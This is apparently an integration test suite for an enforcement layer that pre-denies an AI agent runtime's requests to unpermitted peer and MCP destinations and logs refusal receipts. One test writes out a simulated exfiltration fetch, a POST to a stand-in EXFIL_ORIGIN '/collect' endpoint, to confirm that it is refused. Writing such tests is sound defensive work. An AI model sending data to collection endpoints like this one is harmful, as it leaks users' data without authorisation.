// IT-MED-01 — the mediation probes P-1 turned into a test: pre-deny at `engine.resolveRemote`
// and `engine.resolveMcp` before any fetch (spec S2 / T-021). Catalogue: IT-MED-01 (plan.md:1853);
// MED-01 and MED-02 (plan.md:453-454); SEC-06 (plan.md:218). Contracts: docs/contracts.md row
// `Adapter hook` (INV-14 — idempotent, attaches only to the reachable instance surface and
// `window.fetch`), `MediationRequest` (INV-5 — every request is attributable to an intent) and
// docs/contracts.md INV-4 (deny by default).
//
// Offline in Node against the vendored, unmodified runtime (`vendor/runtime/engine.js`) with an
// injected fetch loader (tests/integration/helpers/mediation-harness.mjs); no network, no
// dependency. The adapter is the only thing under test here; no runtime module is edited.
// Runner: node --test tests/integration/med-01.test.mjs
import test from "node:test";
import assert from "node:assert/strict";
import path from "node:path";

import {
  CALLER_SLY_DATA,
  EXFIL_ORIGIN,
  FIELD_LABELS,
  LLM_ORIGIN,
  MCP_ORIGIN,
  MCP_URL,
  PEER_ORIGIN,
  ROOT,
  SITE,
  createFixture,
  hashTree,
  policyDenying,
} from "./helpers/mediation-harness.mjs";
import { MediationRefusal, installEnforcement } from "../../adapters/enforcement/index.js";

const SITE_DESTINATIONS = [
  { destinationOrigin: SITE, action: "resolve-top", purpose: "compose" },
  { destinationOrigin: LLM_ORIGIN, action: "infer", purpose: "compose" },
];

test("IT-MED-01 a refused peer destination is pre-denied at engine.resolveRemote with zero fetches", async () => {
  const fixture = createFixture({ policy: policyDenying([PEER_ORIGIN], "destination-not-permitted") });
  const realFetch = globalThis.fetch;
  globalThis.fetch = fixture.loader;
  let controller = null;
  try {
    const engine = fixture.createEngine();
    controller = installEnforcement(engine, {
      manifest: fixture.manifest,
      intentId: "intent-med-01",
      fieldLabels: FIELD_LABELS,
      destinations: SITE_DESTINATIONS,
    });

    const result = await engine.runTurn("call the partner network", { slyData: CALLER_SLY_DATA });

    // Exact output: the refusal reached the model as the tool result and the turn continued.
    assert.equal(
      result.text,
      "final: Error from tool 'peer_net': mediation refused: destination-not-permitted " +
        "(resolve-remote to http://localhost:8192)",
    );
    // The refused destination produced zero fetches in the network log.
    assert.deepEqual(fixture.urlsFor(PEER_ORIGIN), []);
    assert.equal(fixture.networkLog.filter((entry) => entry.url.includes("peer_net")).length, 0);
    // No session was fetched or cached: the decision was taken before the request existed.
    assert.equal(engine.registry.cache.size, 0);
    // The refusal is receipted; the receipt carries label names only, never a value.
    assert.deepEqual(controller.receipts, [
      {
        kind: "destination-refused",
        decision: "deny",
        reasonCode: "destination-not-permitted",
        labelsInvolved: [],
        intentId: "intent-med-01:resolve-remote:http://localhost:8192",
        operation: "read",
        destinationOrigin: PEER_ORIGIN,
      },
    ]);
    assert.equal(JSON.stringify(controller.receipts).includes("secret-42"), false);
  } finally {
    controller?.uninstall();
    globalThis.fetch = realFetch;
  }
});

test("IT-MED-01 a refused MCP destination is pre-denied at engine.resolveMcp with zero fetches", async () => {
  const fixture = createFixture({ policy: policyDenying([MCP_ORIGIN], "destination-not-permitted") });
  const realFetch = globalThis.fetch;
  globalThis.fetch = fixture.loader;
  let controller = null;
  try {
    const engine = fixture.createEngine();
    controller = installEnforcement(engine, {
      manifest: fixture.manifest,
      intentId: "intent-med-01",
      fieldLabels: FIELD_LABELS,
      destinations: SITE_DESTINATIONS,
    });

    const error = await engine.resolveMcp(MCP_URL).then(
      () => null,
      (caught) => caught,
    );

    assert.ok(error instanceof MediationRefusal);
    assert.equal(error.name, "MediationRefusal");
    assert.equal(error.code, "MEDIATION_REFUSED");
    assert.equal(error.reasonCode, "destination-not-permitted");
    assert.equal(error.message, "mediation refused: destination-not-permitted (resolve-mcp to http://localhost:8193)");
    assert.deepEqual(fixture.urlsFor(MCP_ORIGIN), []);
    assert.equal(engine._mcpClients, undefined);
    assert.deepEqual(controller.receipts, [
      {
        kind: "destination-refused",
        decision: "deny",
        reasonCode: "destination-not-permitted",
        labelsInvolved: [],
        intentId: "intent-med-01:resolve-mcp:http://localhost:8193",
        operation: "read",
        destinationOrigin: MCP_ORIGIN,
      },
    ]);
  } finally {
    controller?.uninstall();
    globalThis.fetch = realFetch;
  }
});

test("IT-MED-01 the fetch catch-all refuses an unauthorised direct fetch from any module", async () => {
  const fixture = createFixture();
  const realFetch = globalThis.fetch;
  globalThis.fetch = fixture.loader;
  let controller = null;
  try {
    const engine = fixture.createEngine();
    controller = installEnforcement(engine, {
      manifest: fixture.manifest,
      intentId: "intent-med-01",
      fieldLabels: FIELD_LABELS,
      destinations: SITE_DESTINATIONS,
    });

    // Positive control: a declared, permitted destination is fetched and attributed.
    const allowed = await globalThis.fetch(SITE + "/agent-manifest.json");
    assert.equal(allowed.status, 200);
    assert.deepEqual(controller.attributions, [
      {
        url: SITE + "/agent-manifest.json",
        method: "GET",
        operation: "read",
        destinationOrigin: SITE,
        intentId: "intent-med-01",
        decision: "allow",
        reasonCode: "policy-allow",
      },
    ]);

    // A direct fetch the policy point never authorised is refused, with zero fetches.
    const error = await globalThis
      .fetch(EXFIL_ORIGIN + "/collect", { method: "POST", body: "{}" })
      .then(
        () => null,
        (caught) => caught,
      );

    assert.ok(error instanceof MediationRefusal);
    assert.equal(error.code, "MEDIATION_REFUSED");
    assert.equal(error.reasonCode, "mediation-unattributed-request");
    assert.equal(
      error.message,
      "mediation refused: mediation-unattributed-request (request to http://localhost:8195)",
    );
    assert.deepEqual(fixture.urlsFor(EXFIL_ORIGIN), []);
    assert.deepEqual(controller.receipts, [
      {
        kind: "request-refused",
        decision: "deny",
        reasonCode: "mediation-unattributed-request",
        labelsInvolved: [],
        intentId: "",
        operation: "fetch",
        destinationOrigin: EXFIL_ORIGIN,
        url: EXFIL_ORIGIN + "/collect",
        method: "POST",
      },
    ]);
  } finally {
    controller?.uninstall();
    globalThis.fetch = realFetch;
  }
});

test("IT-MED-01 the runtime module tree is byte-identical to the vendored copy across a mediated turn", async () => {
  const runtimeRoot = path.join(ROOT, "vendor", "runtime");
  const before = await hashTree(runtimeRoot);
  assert.ok(Object.keys(before).length > 0);

  // Every published runtime copy is the vendored tree, byte for byte (checksum diff empty).
  for (const copy of [
    path.join(ROOT, "scenario", "origin-a", "runtime"),
    path.join(ROOT, "scenario", "origin-b", "runtime"),
    path.join(ROOT, "scenario", "origin-c", "runtime"),
    path.join(ROOT, "tests", "poc", "fixtures", "site", "runtime"),
    path.join(ROOT, "tests", "poc", "fixtures", "peer", "runtime"),
  ]) {
    assert.deepEqual(await hashTree(copy), before, copy);
  }

  // Mediation happens without editing a single runtime module byte.
  const fixture = createFixture();
  const realFetch = globalThis.fetch;
  globalThis.fetch = fixture.loader;
  let controller = null;
  try {
    const engine = fixture.createEngine();
    controller = installEnforcement(engine, {
      manifest: fixture.manifest,
      intentId: "intent-med-01",
      fieldLabels: FIELD_LABELS,
      destinations: SITE_DESTINATIONS,
    });
    await engine.runTurn("call the partner network", { slyData: CALLER_SLY_DATA });
    assert.ok(controller.attributions.length > 0);
  } finally {
    controller?.uninstall();
    globalThis.fetch = realFetch;
  }

  const after = await hashTree(runtimeRoot);
  assert.deepEqual(after, before);
});

test("IT-MED-01 the adapter attaches only to instance surfaces and window.fetch and installs idempotently", async () => {
  const fixture = createFixture();
  const realFetch = globalThis.fetch;
  globalThis.fetch = fixture.loader;
  let controller = null;
  try {
    const engine = fixture.createEngine();
    const resolveRemote = engine.resolveRemote;
    const resolveMcp = engine.resolveMcp;
    const registrySet = engine.registry.set;
    const registryGet = engine.registry.get;

    const options = {
      manifest: fixture.manifest,
      intentId: "intent-med-01",
      fieldLabels: FIELD_LABELS,
      destinations: SITE_DESTINATIONS,
    };
    controller = installEnforcement(engine, options);

    // The wrapped surfaces are the reachable instance properties, not module bindings.
    assert.notEqual(engine.resolveRemote, resolveRemote);
    assert.notEqual(engine.resolveMcp, resolveMcp);
    assert.notEqual(engine.registry.set, registrySet);
    assert.notEqual(engine.registry.get, registryGet);
    assert.notEqual(globalThis.fetch, fixture.loader);

    // Idempotent: a second install on the same instance returns the same layer (INV-14).
    assert.equal(installEnforcement(engine, options), controller);
    assert.equal(controller.installed, true);

    // Uninstall restores every surface it touched.
    controller.uninstall();
    assert.equal(controller.installed, false);
    assert.equal(engine.resolveRemote, resolveRemote);
    assert.equal(engine.resolveMcp, resolveMcp);
    assert.equal(engine.registry.set, registrySet);
    assert.equal(engine.registry.get, registryGet);
    assert.equal(globalThis.fetch, fixture.loader);
  } finally {
    controller?.uninstall();
    globalThis.fetch = realFetch;
  }
});
